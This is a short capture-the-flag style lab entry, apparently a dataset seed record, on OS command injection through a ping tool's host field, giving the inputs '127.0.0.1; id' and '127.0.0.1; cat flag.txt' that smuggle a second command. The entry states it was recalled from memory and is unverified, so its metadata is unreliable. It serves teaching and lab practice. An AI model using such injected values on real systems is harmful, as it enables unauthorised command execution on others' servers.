---
challenge: "Command injection intro"
ctf: "generic / lab"
year: 2020
category: web
difficulty: medium
points: 0
techniques: [command-injection]
tools: [browser, burp]
tags: [web, command-injection, rce]
source_url: "https://owasp.org/www-community/attacks/Command_Injection"
license: "unknown"
scrape_date: "2026-12-09"
has_runnable_env: true
flag_format: "flag{...}"
verified: false
status: seed
train_ok: true
---

> [!warning] Unverified (hand-converted from recall)
> Recalled from memory to seed the schema, not re-checked against the source. The flag, exact points, year, source URL, and license may be wrong. Verify before relying on this entry.

## Challenge description

A "network tools" page runs `ping <host>` on user input. A representative
command-injection target.

## Recon

The host field reaches a shell; appending a separator runs extra commands.

## Key idea

OS command injection via shell metacharacters. See [[command-injection]].

## Solution steps

1. Confirm with `127.0.0.1; id`.
2. Read the flag: `127.0.0.1; cat flag.txt` (adjust path from recon).

## Solve script

```
# host field:  127.0.0.1; cat flag.txt
```

## Flag

```
flag{...}   # (template, unverified)
```

## Source

- OWASP command injection
